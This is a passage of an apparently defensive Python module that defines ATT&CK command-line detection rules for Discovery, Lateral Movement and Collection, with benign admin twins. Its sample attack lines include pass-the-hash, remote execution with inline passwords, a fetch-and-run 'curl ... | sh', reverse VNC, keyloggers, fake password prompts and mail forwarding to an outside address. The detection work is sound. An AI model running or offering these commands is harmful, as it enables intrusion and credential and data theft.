"""v14 P-DEPTH4 (PREREG-v14-ADDENDUM-4): sub-technique depth for the four
tactics that claimed 0 (tactic, sub-technique) pairs in v13: Discovery
(TA0007), Lateral Movement (TA0008), Collection (TA0009), Impact (TA0040).

What a detector here is, stated plainly (same design as exec_cred.py and
impair.py). Each sub-technique has 2 or 3 frozen regular expressions over
the process command line, one per exploit VARIANT, and at least one
benign TWIN: the closest legitimate admin action, which must never fire.
A rule fires only when the command line matches; a binary name alone is
never enough. One RULE detector per tactic emits one finding per matched
sub-technique, under that tactic.

Provenance. Patterns follow public detection content (SigmaHQ
process_creation rules, Atomic Red Team tests, MITRE ATT&CK procedure
examples, public DFIR reports); no vendor or employer content. They were
drafted per tactic, then reviewed: every variant must match its own regex,
no twin may match any regex of any tactic, and no pattern may match the
synthetic benign baseline ("<process> --user uNNN"). The import-time
check below enforces the first two; tests/test_v14_depth4.py pins all.

Sub-technique IDs are the ATT&CK tactic pages' lists (checked on the live
site, v20.1, whose per-tactic sub counts equal the v19.2 denominators in
config.PER_TACTIC_SUBS) and are checked against the v19.2 revoked and
deprecated lists (attack_ids.py) at import.

Honest limits. A single command-line pattern sees only what one process
start shows. Sub-techniques that live in-process, in browsers, in web
APIs or on network gear are listed in SKIPPED with the reason and are not
claimed. Discovery commands are common admin activity: these rules target
the enumeration forms attackers use, and the twins are the look-up forms
admins use; real environments will still show admin enumeration, which is
why these rules corroborate (family RULE, not anchor-qualifying) rather
than open a case alone.
"""
from __future__ import annotations

import re

DEPTH4_VERSION = "depth4-1.1.0"   # 1.1.0: + Command and Control (P-DEPTH5)
DEPTH4_SEED_OFFSET = 5600
DEPTH4_SALT = 0xD4D4C0DE  # dedicated stream; no other module draws from it

# --- content tables (reviewed; see module docstring) ---
DISCOVERY_VARIANTS = {'T1016.002': [('netsh_wlan_profiles_enum',
                'netsh.exe wlan show profiles',
                '^netsh(\\.exe)?\\s+wlan\\s+show\\s+profiles?\\s*$',
                ''),
               ('netsh_wlan_key_clear',
                'netsh.exe wlan show profile name=* key=clear',
                '^netsh(\\.exe)?\\s+wlan\\s+show\\s+profiles?\\s+.*key\\s*=\\s*clear',
                ''),
               ('linux_nm_psk_grep',
                "sudo grep -r '^psk=' /etc/NetworkManager/system-connections/",
                '^sudo\\s+grep\\s+.*psk=.*/etc/networkmanager/system-connections',
                '')],
 'T1069.001': [('net_localgroup_enum',
                'net.exe localgroup',
                '^net1?(\\.exe)?\\s+localgroup\\s*$',
                ''),
               ('net_localgroup_admins',
                'net.exe localgroup administrators',
                '^net1?(\\.exe)?\\s+localgroup\\s+\\"?administrators\\"?\\s*$',
                ''),
               ('ps_get_localgroup_all',
                'powershell.exe -c Get-LocalGroup',
                '^powershell(\\.exe)?\\s+.*\\bget-localgroup\\s*(\\||$)',
                '')],
 'T1069.002': [('net_group_domain_enum',
                'net.exe group /domain',
                '^net1?(\\.exe)?\\s+group\\s+/do(main)?\\s*$',
                ''),
               ('net_group_domain_admins',
                'net.exe group "Domain Admins" /domain',
                '^net1?(\\.exe)?\\s+group\\b(?!.*\\s/(add|del(ete)?)\\b)(?=.*\\s"?(domain|enterprise) '
                'admins"?(\\s|$))(?=.*\\s/do(main)?\\b)',
                ''),
               ('adfind_group',
                'adfind.exe -f (objectcategory=group)',
                '^adfind(\\.exe)?\\s+.*-f\\s+\\"?\\(?objectcategory=group',
                '')],
 'T1069.003': [('aws_iam_list_groups',
                'aws iam list-groups',
                '^aws(\\s+--[\\w-]+(\\s+(?!-)\\S+)?)*\\s+iam\\s+list-groups(\\s|$)',
                ''),
               ('az_ad_group_list',
                'az ad group list --query [].displayName',
                '^az\\s+ad\\s+group\\s+list(\\s|$)',
                ''),
               ('ps_get_azureadgroup_all',
                'powershell.exe -c Get-AzureADGroup -All $true',
                '^powershell(\\.exe)?\\s+.*\\bget-azureadgroup\\s+-all\\s+\\$?true',
                '')],
 'T1087.001': [('net_user_enum', 'net.exe user', '^net1?(\\.exe)?\\s+user\\s*$', ''),
               ('ps_get_localuser_all',
                'powershell.exe -c Get-LocalUser | Select-Object Name,Enabled',
                '^powershell(\\.exe)?\\s+.*\\bget-localuser\\s*(\\||$)',
                ''),
               ('wmic_useraccount_get',
                'wmic.exe useraccount get /ALL',
                '^wmic(\\.exe)?(\\s+/\\S+)*\\s+useraccount\\s+get\\b',
                '')],
 'T1087.002': [('net_user_domain_enum',
                'net.exe user /domain',
                '^net1?(\\.exe)?\\s+user\\s+/do(main)?\\s*$',
                ''),
               ('adfind_person',
                'adfind.exe -f (objectcategory=person)',
                '^adfind(\\.exe)?\\s+.*-f\\s+\\"?\\(?objectcategory=person',
                ''),
               ('ps_get_aduser_filter_all',
                'powershell.exe -c Get-ADUser -Filter * -Properties *',
                '^powershell(\\.exe)?\\s+.*\\bget-aduser\\s+-filter\\s+[\'\\"]?\\*',
                '')],
 'T1087.003': [('mailsniper_gal',
                'powershell.exe -ep bypass -c Get-GlobalAddressList -ExchHostname '
                'mail.corp.example -UserName corp\\jdoe -Password Spring2026! -OutFile gal.txt',
                '^powershell(\\.exe)?\\s+.*\\bget-globaladdresslist\\b',
                ''),
               ('ps_get_mailbox_unlimited',
                'powershell.exe -c Get-Mailbox -ResultSize Unlimited | Select-Object '
                'PrimarySmtpAddress',
                '^powershell(\\.exe)?\\s+.*\\bget-mailbox\\s+.*-resultsize\\s+unlimited',
                '')],
 'T1087.004': [('aws_iam_list_users',
                'aws iam list-users',
                '^aws(\\s+--[\\w-]+(\\s+(?!-)\\S+)?)*\\s+iam\\s+list-users(\\s|$)',
                ''),
               ('az_ad_user_list',
                'az ad user list --query [].userPrincipalName',
                '^az\\s+ad\\s+user\\s+list(\\s|$)',
                ''),
               ('ps_get_azureaduser_all',
                'powershell.exe -c Get-AzureADUser -All $true',
                '^powershell(\\.exe)?\\s+.*\\bget-azureaduser\\s+-all\\s+\\$?true',
                '')],
 'T1497.001': [('dmidecode_vm_vendor_grep',
                "sudo dmidecode | egrep -i 'manufacturer|product|vendor' | grep -iE "
                "'Oracle|VirtualBox|VMWare|Parallels'",
                '^(sudo\\s+)?dmidecode\\b.*\\|.*\\b(virtualbox|vmware|parallels|qemu)\\b',
                ''),
               ('dmesg_hypervisor_grep',
                'bash -c dmesg | grep -i -e vmware -e virtualbox -e qemu',
                '^(ba)?sh\\s+-c\\s+.*\\bdmesg\\s*\\|\\s*grep\\b.*\\b(vmware|virtualbox|qemu|hypervisor)\\b',
                ''),
               ('ps_wmi_model_vm_match',
                'powershell.exe -c if((Get-WmiObject Win32_ComputerSystem).Model -match '
                "'Virtual|VMware|VirtualBox'){exit}",
                '^powershell(\\.exe)?\\s+.*win32_(computersystem|bios|fan|cachememory)\\b.*-match\\s+.*\\b(vmware|virtualbox|vbox|qemu|virtual)\\b',
                'SYNTHETIC')],
 'T1518.001': [('wmic_securitycenter2_av',
                'wmic.exe /Namespace:\\\\root\\SecurityCenter2 Path AntiVirusProduct Get '
                'displayName /Format:List',
                '^wmic(\\.exe)?\\s+.*securitycenter2.*antivirusproduct',
                ''),
               ('ps_cim_securitycenter2_av',
                'powershell.exe -c Get-CimInstance -Namespace root/SecurityCenter2 -ClassName '
                'AntivirusProduct',
                '^powershell(\\.exe)?\\s+.*securitycenter2.*antivirusproduct',
                ''),
               ('seatbelt_antivirus',
                'Seatbelt.exe AntiVirus',
                '^seatbelt(\\.exe)?\\s+.*\\bantivirus\\b',
                '')],
 'T1518.002': [('ps_service_backup_vendor_sweep',
                "powershell.exe -c Get-Service | Where-Object {$_.DisplayName -match 'Veeam|Backup "
                "Exec|Acronis|Commvault'}",
                '^(powershell|pwsh)(\\.exe)?\\s.*\\b(veeam|acronis|backup '
                '?exec|commvault|arcserve)\\|(veeam|acronis|backup ?exec|commvault|arcserve)\\b',
                'SYNTHETIC'),
               ('wmic_product_backup_like',
                'wmic.exe product where "name like \'%Veeam%\'" get name,version',
                '^wmic(\\.exe)?(\\s+/\\S+)*\\s+product\\s+where\\s+.*like\\s+.*%(veeam|acronis|backup '
                '?exec|commvault|arcserve)',
                'SYNTHETIC')],
 'T1614.001': [('reg_query_nls_language',
                'reg.exe query HKLM\\System\\CurrentControlSet\\Control\\Nls\\Language',
                '^reg(\\.exe)?\\s+query\\s+\\"?hklm\\\\system\\\\currentcontrolset\\\\control\\\\nls\\\\language\\b',
                ''),
               ('dism_get_intl',
                'dism.exe /online /get-intl',
                '^dism(\\.exe)?\\b(?=.*\\s/online\\b)(?=.*\\s/get-intl\\b)',
                '')]}

DISCOVERY_TWINS = {'T1016.002': [('netsh_wlan_interfaces',
                'netsh.exe wlan show interfaces',
                'user checks Wi-Fi signal'),
               ('netsh_wlan_profile_single',
                'netsh.exe wlan show profile name=CorpWiFi',
                'check one profile without key')],
 'T1069.001': [('net_localgroup_add',
                'net.exe localgroup administrators jdoe /add',
                'admin grants local admin'),
               ('ps_get_localgroup_name',
                'powershell.exe -c Get-LocalGroup -Name "Remote Desktop Users"',
                'check one local group')],
 'T1069.002': [('net_group_add_member',
                'net.exe group "Helpdesk" jdoe /add /domain',
                'admin adds member to a group'),
               ('ps_get_adgroup_identity',
                'powershell.exe -c Get-ADGroup -Identity Helpdesk',
                'lookup one AD group'),
               ('net_group_da_add_member',
                'net.exe group "Domain Admins" jdoe /add /domain',
                'membership change, a different technique (not enumeration)')],
 'T1069.003': [('aws_iam_list_groups_for_user',
                'aws iam list-groups-for-user --user-name jdoe',
                "check one user's groups"),
               ('az_ad_group_show',
                'az ad group show --group Helpdesk',
                'inspect one Entra group')],
 'T1087.001': [('net_user_single', 'net.exe user jdoe', 'lookup of one named local account'),
               ('ps_get_localuser_name',
                'powershell.exe -c Get-LocalUser -Name jdoe',
                'check one local account'),
               ('wmic_useraccount_where',
                "wmic.exe useraccount where name='jdoe' get sid",
                'resolve one account SID')],
 'T1087.002': [('net_user_single_domain',
                'net.exe user jdoe /domain',
                'helpdesk checks one domain user'),
               ('ps_get_aduser_identity',
                'powershell.exe -c Get-ADUser -Identity jdoe',
                'lookup one AD user')],
 'T1087.003': [('ps_get_mailbox_identity',
                'powershell.exe -c Get-Mailbox -Identity jdoe',
                'admin inspects one mailbox')],
 'T1087.004': [('aws_iam_get_user', 'aws iam get-user --user-name jdoe', 'inspect one IAM user'),
               ('az_ad_user_show',
                'az ad user show --id jdoe@corp.example',
                'inspect one Entra user')],
 'T1497.001': [('dmidecode_memory', 'sudo dmidecode -t memory', 'admin inventories RAM'),
               ('systemctl_vmtools',
                'systemctl status vmtoolsd',
                'admin checks guest tools service'),
               ('ps_wmi_model',
                'powershell.exe -c (Get-WmiObject Win32_ComputerSystem).Model',
                'asset inventory of model')],
 'T1518.001': [('sc_query_windefend', 'sc.exe query WinDefend', 'check one AV service status'),
               ('ps_get_mpcomputerstatus',
                'powershell.exe -c Get-MpComputerStatus',
                'admin checks Defender health')],
 'T1518.002': [('sc_query_veeam', 'sc.exe query VeeamBackupSvc', 'backup admin checks one service'),
               ('ps_get_service_veeam',
                'powershell.exe -c Get-Service -Name VeeamBackupSvc',
                'check one backup service')],
 'T1614.001': [('control_intl', 'control.exe intl.cpl', 'user opens region settings'),
               ('dism_get_features',
                'dism.exe /online /get-features',
                'admin lists optional features')]}

DISCOVERY_SKIPPED = {'T1016.001': 'connectivity checks (ping/curl/Test-NetConnection to an external host) are '
              'indistinguishable from benign use without real public-IP-service names, which are '
              'disallowed',
 'T1497.002': 'user-activity checks (mouse clicks/movement, recent files) are made via in-process '
              'API calls, not visible in a command line',
 'T1497.003': 'time-based evasion uses in-process sleeps/timer APIs; command-line delays (timeout, '
              'ping loopback) are ubiquitous in benign scripts'}

LATERAL_VARIANTS = {'T1021.001': [('cmdkey_termsrv_stored_pass',
                'cmdkey.exe /generic:TERMSRV/srv01.corp.example /user:CORP\\admin '
                '/pass:Summer2026!',
                '^cmdkey(\\.exe)?\\b(?=.*\\s/generic:\\s*TERMSRV/\\S+)(?=.*\\s/pass:\\S+)',
                ''),
               ('reg_enable_rdp_fdeny',
                'reg.exe add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v '
                'fDenyTSConnections /t REG_DWORD /d 0 /f',
                '^reg(\\.exe)?\\s+add\\b(?=.*Terminal '
                'Server)(?=.*fDenyTSConnections)(?=.*\\s/d\\s+0\\b)',
                ''),
               ('sharprdp_remote_exec',
                'SharpRDP.exe computername=srv01.corp.example '
                'command="C:\\Windows\\System32\\cmd.exe /c whoami" username=CORP\\admin '
                'password=Summer2026!',
                '^sharprdp(\\.exe)?\\s.*computername=\\S+.*command=',
                '')],
 'T1021.002': [('net_use_admin_share',
                'net.exe use \\\\10.0.0.5\\ADMIN$ /user:CORP\\admin Summer2026!',
                '^net1?(\\.exe)?\\s+use\\s+(\\S+:\\s+)?\\\\\\\\[^\\\\\\s]+\\\\(admin|[a-z])\\$',
                ''),
               ('psexec_remote_with_creds',
                'psexec.exe \\\\srv01.corp.example -accepteula -u CORP\\admin -p Summer2026! -s '
                'cmd.exe',
                '^psexec(64)?(\\.exe)?\\b(?=.*\\s\\\\\\\\\\S+)(?=.*\\s-u\\s+\\S+)(?=.*\\s-p\\s+\\S+)',
                ''),
               ('impacket_smbexec_inline_pass',
                'impacket-smbexec corp.example/admin:Summer2026!@10.0.0.5',
                '^impacket-(smbexec|psexec)\\s+[^\\s/]+/[^\\s:]+:\\S+@\\S+',
                '')],
 'T1021.003': [('ps_mmc20_progid',
                'powershell.exe -c '
                '"[activator]::CreateInstance([type]::GetTypeFromProgID(\'MMC20.Application\',\'10.0.0.5\')).Document.ActiveView.ExecuteShellCommand(\'cmd.exe\',$null,\'/c '
                'calc.exe\',\'7\')"',
                '^(powershell|pwsh)(\\.exe)?\\s.*GetTypeFromProgID\\(\\s*[\'\\"]MMC20\\.Application[\'\\"]\\s*,',
                ''),
               ('ps_shellwindows_clsid',
                'powershell.exe -c '
                '"$o=[activator]::CreateInstance([type]::GetTypeFromCLSID(\'9BA05972-F6A8-11CF-A442-00A0C90A8F39\',\'10.0.0.5\')); '
                "$o.Item().Document.Application.ShellExecute('cmd.exe','/c "
                'whoami\',\'C:\\Windows\\System32\',$null,0)"',
                '^(powershell|pwsh)(\\.exe)?\\s.*GetTypeFromCLSID\\(\\s*[\'\\"]\\{?(9BA05972-F6A8-11CF-A442-00A0C90A8F39|C08AFD90-F2A1-11D1-8455-00A0C91F3880)\\}?[\'\\"]\\s*,',
                ''),
               ('impacket_dcomexec',
                'impacket-dcomexec -object MMC20 corp.example/admin:Summer2026!@10.0.0.5',
                '^(impacket-dcomexec|dcomexec(\\.py)?)\\s.*\\S+@\\S+',
                '')],
 'T1021.004': [('sshpass_ssh_inline_pass',
                'sshpass -p Summer2026! ssh -o StrictHostKeyChecking=no root@10.0.0.5',
                '^sshpass\\s+-p\\s*\\S+\\s+ssh\\s',
                ''),
               ('plink_pw_batch',
                'plink.exe -ssh -batch -pw Summer2026! root@10.0.0.5 "id; uname -a"',
                '^plink(\\.exe)?\\b.*\\s-pw\\s+\\S+',
                ''),
               ('ssh_nohostkey_devnull_spread',
                'ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -i /tmp/.k '
                'root@10.0.0.7 "curl -s http://203.0.113.9/s.sh | sh"',
                '^ssh\\b(?=.*StrictHostKeyChecking=no)(?=.*UserKnownHostsFile=/dev/null)',
                '')],
 'T1021.005': [('ultravnc_reverse_connect',
                'winvnc.exe -autoreconnect -connect 203.0.113.5::5500 -run',
                '^winvnc(\\.exe)?\\s.*-connect\\s+\\S+',
                ''),
               ('tightvnc_controlservice_connect',
                'tvnserver.exe -controlservice -connect 203.0.113.5::5500',
                '^tvnserver(\\.exe)?\\s.*-control(service|app)\\s+-connect\\s+\\S+',
                '')],
 'T1021.006': [('winrs_remote_with_creds',
                'winrs.exe -r:http://srv01.corp.example:5985 -u:CORP\\admin -p:Summer2026! cmd.exe '
                '/c whoami',
                '^winrs(\\.exe)?\\b(?=.*\\s-r(emote)?:\\S+)(?=.*\\s-p(assword)?:\\S+)',
                ''),
               ('evil_winrm_session',
                'evil-winrm -i 10.0.0.5 -u administrator -p Summer2026!',
                '^evil-winrm(\\.rb)?\\s.*-i\\s+\\S+',
                ''),
               ('winrm_vbs_create_process',
                'cscript.exe //nologo C:\\Windows\\System32\\winrm.vbs invoke Create '
                'wmicimv2/Win32_Process @{CommandLine="cmd.exe /c whoami"} '
                '-r:http://srv01.corp.example:5985',
                '^cscript(\\.exe)?\\s.*winrm(\\.vbs)?\\s+i(nvoke)?\\s+create\\s+wmicimv2/Win32_Process',
                '')],
 'T1021.008': [('aws_serial_console_push_key',
                'aws ec2-instance-connect send-serial-console-ssh-public-key --instance-id '
                'i-0abc123def4567890 --serial-port 0 --ssh-public-key file://k.pub --region '
                'us-east-1',
                '^aws(\\s+--[\\w-]+(\\s+(?!-)\\S+)?)*\\s+ec2-instance-connect\\s+send-serial-console-ssh-public-key\\b',
                ''),
               ('az_serial_console_connect',
                'az serial-console connect --resource-group rg-prod --name vm-db01',
                '^az\\s+serial-console\\s+connect\\s',
                '')],
 'T1550.001': [('ps_connect_azaccount_token',
                'powershell.exe Connect-AzAccount -AccessToken '
                'eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.e30.sig -AccountId admin@corp.example',
                '^(powershell|pwsh)(\\.exe)?\\s.*Connect-(AzAccount|MgGraph|AzureAD)\\s.*-(AccessToken|AadAccessToken|MicrosoftGraphAccessToken)\\s+\\S+',
                ''),
               ('ps_tokentactics_refresh',
                'powershell.exe Invoke-RefreshToMSGraphToken -domain corp.example -refreshToken '
                '0.AAAAexampleRefreshToken',
                '^(powershell|pwsh)(\\.exe)?\\s.*Invoke-RefreshTo\\w+Token\\s.*-refreshToken\\s+\\S+',
                '')],
 'T1550.002': [('mimikatz_sekurlsa_pth',
                'mimikatz.exe "privilege::debug" "sekurlsa::pth /user:admin /domain:corp.example '
                '/ntlm:31d6cfe0d16ae931b73c59d7e0c089c0 /run:cmd.exe" exit',
                'sekurlsa::pth\\s.*/(ntlm|rc4|aes128|aes256):[0-9a-f]{32}',
                ''),
               ('impacket_hashes',
                'impacket-psexec -hashes '
                'aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0 '
                'corp.example/admin@10.0.0.5',
                '^impacket-\\w+\\s.*-hashes\\s+([0-9a-f]{32})?:[0-9a-f]{32}',
                ''),
               ('crackmapexec_hash_spray',
                'crackmapexec smb 10.0.0.0/24 -u administrator -H 31d6cfe0d16ae931b73c59d7e0c089c0 '
                '--local-auth -x whoami',
                '^(crackmapexec|cme|nxc|netexec)\\b(?=.*\\s-H\\s+([0-9a-f]{32}:)?[0-9a-f]{32})',
                '')],
 'T1550.003': [('rubeus_ptt',
                'Rubeus.exe ptt '
                '/ticket:doIFmjCCBZagAwIBBaEDAgEWooIEpDCCBKBhggScMIIEmKADAgEFoQ0bC0NPUlAuRVhBTVBMRQ==',
                '^rubeus(\\.exe)?\\s+ptt\\s.*/ticket:\\S+',
                ''),
               ('mimikatz_kerberos_ptt',
                'mimikatz.exe "kerberos::ptt C:\\Users\\Public\\admin@krbtgt-CORP.EXAMPLE.kirbi" '
                'exit',
                'kerberos::ptt\\s+\\S+',
                ''),
               ('impacket_kerberos_ccache',
                'impacket-wmiexec -k -no-pass corp.example/admin@srv01.corp.example',
                '^impacket-\\w+\\b(?=.*\\s-k\\b)(?=.*\\s-no-pass\\b)',
                '')],
 'T1563.001': [('ssh_identityagent_foreign_sock',
                'ssh -o IdentityAgent=/tmp/ssh-XyZ12AbC/agent.4821 root@srv02.corp.example',
                '^ssh\\s.*-o\\s*IdentityAgent=/tmp/ssh-[^/\\s]+/agent\\.\\d+',
                ''),
               ('env_ssh_auth_sock_reuse',
                'env SSH_AUTH_SOCK=/tmp/ssh-QwE98rTy/agent.3177 ssh -A admin@srv03.corp.example',
                '^env\\s+(\\S+=\\S+\\s+)*SSH_AUTH_SOCK=/tmp/ssh-[^/\\s]+/agent\\.\\d+\\s+(\\S+=\\S+\\s+)*(ssh|ssh-add|scp)\\b',
                '')],
 'T1563.002': [('tscon_dest_rdp_tcp',
                'tscon.exe 2 /dest:rdp-tcp#55',
                '^tscon(\\.exe)?\\s+\\d+\\s+/dest:rdp-tcp#?\\d*',
                ''),
               ('sc_create_tscon_service',
                'sc.exe create sesshijack binpath= "cmd.exe /k tscon 2 /dest:rdp-tcp#55"',
                '^sc(\\.exe)?\\s+(\\\\\\\\\\S+\\s+)?create\\s.*binpath=.*tscon(\\.exe)?\\s+\\d+\\s+/dest:',
                ''),
               ('mimikatz_ts_remote',
                'mimikatz.exe "privilege::debug" "token::elevate" "ts::remote /id:2" exit',
                'ts::remote\\s+/id:\\d+',
                '')]}

LATERAL_TWINS = {'T1021.001': [('mstsc_admin_target',
                'mstsc.exe /v:srv01.corp.example /admin',
                'admin interactive RDP without scripted stored creds'),
               ('cmdkey_list', 'cmdkey.exe /list', 'listing stored credentials'),
               ('reg_query_rdp',
                'reg.exe query "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v '
                'fDenyTSConnections',
                'audit query of RDP setting')],
 'T1021.002': [('net_use_dept_share',
                'net.exe use Z: \\\\fs01.corp.example\\Finance /persistent:yes',
                'mapping a normal departmental share'),
               ('psexec_no_creds',
                'psexec.exe \\\\srv01.corp.example -accepteula ipconfig /all',
                'admin psexec under own session, no inline creds')],
 'T1021.003': [('mmc_compmgmt_remote',
                'mmc.exe compmgmt.msc /computer=srv01.corp.example',
                'admin remote computer management'),
               ('dcomcnfg', 'dcomcnfg.exe', 'opening DCOM config')],
 'T1021.004': [('ssh_plain', 'ssh admin@srv01.corp.example', 'normal interactive ssh'),
               ('ssh_accept_new',
                'ssh -o StrictHostKeyChecking=accept-new deploy@build01.corp.example',
                'CI deploy with TOFU host keys'),
               ('plink_saved_session', 'plink.exe -load prod-bastion', 'PuTTY saved session')],
 'T1021.005': [('vncviewer_plain', 'vncviewer.exe srv01.corp.example::5900', 'helpdesk viewer'),
               ('tvnserver_config',
                'tvnserver.exe -controlservice -configapp',
                'opening TightVNC config')],
 'T1021.006': [('winrs_no_creds',
                'winrs.exe -r:srv01.corp.example ipconfig /all',
                'admin winrs under own Kerberos identity'),
               ('winrm_quickconfig', 'winrm.cmd quickconfig -q', 'enabling WinRM'),
               ('winrm_get_config',
                'cscript.exe //nologo C:\\Windows\\System32\\winrm.vbs get winrm/config',
                'reading WinRM config')],
 'T1021.008': [('aws_ssm_describe',
                'aws ssm describe-instance-information --region us-east-1',
                'inventory query'),
               ('aws_serial_status',
                'aws ec2 get-serial-console-access-status --region us-east-1',
                'checking serial console setting'),
               ('az_vm_list', 'az vm list --output table', 'listing VMs')],
 'T1550.001': [('ps_connect_azaccount_interactive',
                'powershell.exe Connect-AzAccount -Tenant corp.example',
                'interactive admin sign-in'),
               ('az_login', 'az login', 'interactive CLI sign-in')],
 'T1550.002': [('runas_netonly',
                'runas.exe /netonly /user:CORP\\admin mmc.exe',
                'admin using alternate creds with password prompt')],
 'T1550.003': [('klist_list', 'klist.exe', 'listing own tickets'),
               ('klist_purge', 'klist.exe purge', 'purging own tickets')],
 'T1563.001': [('ssh_own_agent_forward',
                'ssh -A admin@bastion01.corp.example',
                "normal agent-forwarded login using the user's own agent"),
               ('ssh_add_list', 'ssh-add -l', 'user listing keys in their own agent')],
 'T1563.002': [('tscon_to_console',
                'tscon.exe 1 /dest:console',
                'common legit script moving own RDP session to console'),
               ('qwinsta_query',
                'qwinsta.exe /server:srv01.corp.example',
                'admin listing sessions')]}

LATERAL_SKIPPED = {'T1021.007': 'Cloud service logins with valid creds (az login, aws configure, Connect-*) are '
              'syntactically identical to admin use; no low-FP single-cmdline pattern.',
 'T1550.004': 'Web session cookie reuse happens inside a browser/HTTP client session, not a '
              'distinctive process command line.'}

COLLECTION_VARIANTS = {'T1056.001': [('powersploit_get_keystrokes',
                'powershell.exe -ep bypass -c "Import-Module .\\Get-Keystrokes.ps1; Get-Keystrokes '
                '-LogPath C:\\Users\\Public\\k.log"',
                '^\\S*(powershell|pwsh)(\\.exe)?\\s.*Get-Keystrokes\\b',
                ''),
               ('logkeys_start',
                'logkeys --start --output /tmp/.k.log',
                '^\\S*logkeys\\s.*(--start|-s)\\b',
                '')],
 'T1056.002': [('ps_promptforcredential_dump',
                'powershell.exe -c "$c=$host.UI.PromptForCredential(\'Windows Security '
                "Update','',[Environment]::UserName,[Environment]::UserDomainName); echo "
                '$c.GetNetworkCredential().Password"',
                '^\\S*(powershell|pwsh)(\\.exe)?\\s.*PromptForCredential\\(.*GetNetworkCredential\\(\\)\\.Password',
                ''),
               ('osascript_hidden_answer',
                'osascript -e \'display dialog "macOS wants to access System Preferences" default '
                'answer "" with icon caution with hidden answer\'',
                '^\\S*osascript\\s.*display dialog.*with hidden answer',
                '')],
 'T1074.001': [('robocopy_docs_to_public',
                'robocopy.exe C:\\Users C:\\ProgramData\\stage *.docx *.xlsx *.pdf /S /XJ',
                '^\\S*(robocopy|xcopy)(\\.exe)?\\s.*\\\\(ProgramData|Users\\\\Public|Windows\\\\Temp|Temp)\\\\.*\\*\\.(docx?|xlsx?|pdf|pst|kdbx)\\b.*\\*\\.(docx?|xlsx?|pdf|pst|kdbx)\\b',
                'SYNTHETIC'),
               ('find_exec_cp_to_tmp',
                'find /home -name "*.pdf" -exec cp {} /tmp/.stage/ ;',
                '^\\S*find\\s.*-i?name\\s+\\S*\\.(pdf|docx?|xlsx?|kdbx|pem|key)\\b.*-exec\\s+cp\\s.*\\s(/tmp|/dev/shm|/var/tmp)/',
                'SYNTHETIC')],
 'T1074.002': [('robocopy_to_admin_share',
                'robocopy.exe C:\\ProgramData\\stage \\\\10.0.0.20\\C$\\Windows\\Temp\\x /E',
                '^\\S*(robocopy|xcopy)(\\.exe)?\\s.*\\\\\\\\[\\w.\\-]+\\\\(ADMIN|C)\\$\\\\(Windows\\\\Temp|ProgramData|Users\\\\Public)',
                'SYNTHETIC'),
               ('scp_hidden_dir_to_tmp',
                'scp -r /tmp/.stage/ jdoe@10.0.0.20:/dev/shm/.s/',
                '^\\S*scp\\b.*\\s(/tmp|/dev/shm|/var/tmp)/\\.\\S*\\s+\\S+@\\S+:(/tmp|/dev/shm|/var/tmp)/',
                'SYNTHETIC')],
 'T1114.001': [('copy_outlook_ost',
                'cmd.exe /c copy %LOCALAPPDATA%\\Microsoft\\Outlook\\jdoe@corp.example.ost '
                'C:\\Users\\Public\\m.ost',
                '(copy|xcopy|robocopy|copy-item)(\\.exe)?\\s.*Microsoft\\\\Outlook\\\\\\S*\\.[op]st\\b',
                'SYNTHETIC'),
               ('outlook_com_inbox_read',
                'powershell.exe -c "$o=New-Object -ComObject Outlook.Application; '
                '$o.GetNamespace(\'MAPI\').GetDefaultFolder(6).Items | Select Subject,Body"',
                '^\\S*(powershell|pwsh)(\\.exe)?\\s.*-ComObject\\s+Outlook\\.Application.*GetDefaultFolder\\(',
                '')],
 'T1114.002': [('mailsniper_search',
                'powershell.exe -ep bypass -c "Import-Module .\\MailSniper.ps1; '
                'Invoke-GlobalMailSearch -ImpersonationAccount svc_ex -ExchHostname '
                'mail.corp.example -Terms \'*password*\'"',
                '^\\S*(powershell|pwsh)(\\.exe)?\\s.*Invoke-(Global|Self)MailSearch\\b',
                ''),
               ('mailbox_export_request',
                'powershell.exe -c "New-MailboxExportRequest -Mailbox ceo -FilePath '
                '\\\\10.0.0.20\\c$\\Users\\Public\\ceo.pst"',
                '^\\S*(powershell|pwsh)(\\.exe)?\\s.*New-MailboxExportRequest\\s',
                '')],
 'T1114.003': [('new_inboxrule_forwardto',
                'powershell.exe -c "New-InboxRule -Name sync -Mailbox jdoe -ForwardTo '
                'collector@example.net -MarkAsRead $true"',
                '^\\S*(powershell|pwsh)(\\.exe)?\\s.*New-InboxRule\\s.*-(ForwardTo|ForwardAsAttachmentTo|RedirectTo)\\s',
                ''),
               ('set_mailbox_forwarding_smtp',
                'powershell.exe -c "Set-Mailbox -Identity jdoe -ForwardingSmtpAddress '
                'smtp:collector@example.net -DeliverToMailboxAndForward $true"',
                '^\\S*(powershell|pwsh)(\\.exe)?\\s.*Set-Mailbox\\s.*-ForwardingSmtpAddress\\s+[\\"\']?(smtp:)?[^\\s$\\"\']+@',
                '')],
 'T1213.001': [('confluence_api_bulk_export',
                'curl -s -u jdoe:Winter2026 '
                '"https://wiki.corp.example/rest/api/content?limit=1000&expand=body.storage"',
                '^\\S*curl(\\.exe)?\\s.*/rest/api/(content|search)\\?.*limit=\\d{3,}',
                'SYNTHETIC'),
               ('conf_thief',
                'python3 conf-thief.py -m https://wiki.corp.example -u jdoe -p Winter2026 -d '
                'dict.txt',
                'conf-thief\\.py\\s.*-m\\s+\\S+',
                '')],
 'T1213.002': [('snaffpoint',
                'SnaffPoint.exe -u https://corp.sharepoint.example -t eyJ0eXAi',
                '^\\S*snaffpoint(\\.exe)?\\s',
                ''),
               ('sharepoint_search_secrets',
                'curl -s --ntlm -u corp\\jdoe:Winter2026 '
                '"https://sp.corp.example/_api/search/query?querytext=\'password\'&rowlimit=500"',
                '^\\S*(curl|wget|powershell|pwsh)(\\.exe)?\\s.*_api/search/query\\?querytext=\\S*(password|passwd|secret|credential)',
                'SYNTHETIC')],
 'T1213.003': [('ghorg_clone_org',
                'ghorg clone corp-example --scm=gitlab --base-url=https://git.corp.example '
                '--token=glpat-xxxx',
                '^\\S*ghorg\\s+clone\\s',
                ''),
               ('gh_repo_list_mass',
                'gh repo list corp-example --limit 4000 --json sshUrl',
                '^\\S*gh(\\.exe)?\\s+repo\\s+list\\s.*--limit\\s+\\d{4,}',
                'SYNTHETIC')],
 'T1213.005': [('slackdump_export',
